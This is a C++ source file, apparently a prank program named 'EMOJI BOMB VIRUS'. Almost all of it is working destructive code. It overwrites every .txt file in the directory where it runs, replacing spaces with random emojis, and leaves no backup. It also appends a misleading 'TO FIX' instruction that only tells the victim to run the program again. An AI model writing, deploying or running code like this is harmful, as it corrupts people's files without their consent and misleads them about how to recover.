#include <iostream>
#include <fstream>
#include <string>
#include <cstdio>
#include <cstdlib>
#include <ctime>
#include <dirent.h>
using namespace std;

int main() {
    srand(time(0));

    string emojis[5] = {"😂", "🤡", "💀", "🔥", "💩"};
    string folder = ".";   // current directory (where you run the exe)

    cout << "=== EMOJI BOMB VIRUS ===\n\n";

    DIR* dir = opendir(folder.c_str());
    if (dir == NULL) {
        cout << "Cannot open folder\n";
        return 1;
    }

    struct dirent* entry;
    while ((entry = readdir(dir)) != NULL) {
        string name = entry->d_name;

        // only .txt files
        int len = name.size();
        if (len < 4) continue;
        if (name.substr(len - 4) != ".txt") continue;

        // build path (Linux uses /)
        string path = name;   // relative — works from current dir

        // read file
        FILE* in = fopen(path.c_str(), "r");
        if (in == NULL) continue;

        string content = "";
        char buffer[1024];
        while (fgets(buffer, sizeof(buffer), in) != NULL)
            content += buffer;
        fclose(in);

        // skip if already bombed
        if (content.find("[EMOJI-BOMB]") != string::npos)
            continue;

        // replace spaces with emojis (random)
        string bombed = "";
        for (int i = 0; i < content.size(); i++) {
            if (content[i] == ' ')
                bombed += emojis[rand() % 5];
            else
                bombed += content[i];
        }

        // write back
        FILE* out = fopen(path.c_str(), "w");
        fprintf(out, "[EMOJI-BOMB]\n");
        fprintf(out, "%s", bombed.c_str());
        fprintf(out, "\n-----\n");
        fprintf(out, "TO FIX: RUN THIS IN TERMINAL:\n");
        fprintf(out, "virus\n");
        fprintf(out, "-----\n");
        fclose(out);

        cout << "BOOM " << name << "\n";
    }
    closedir(dir);

    cout << "\nDone.\n";
    return 0;
}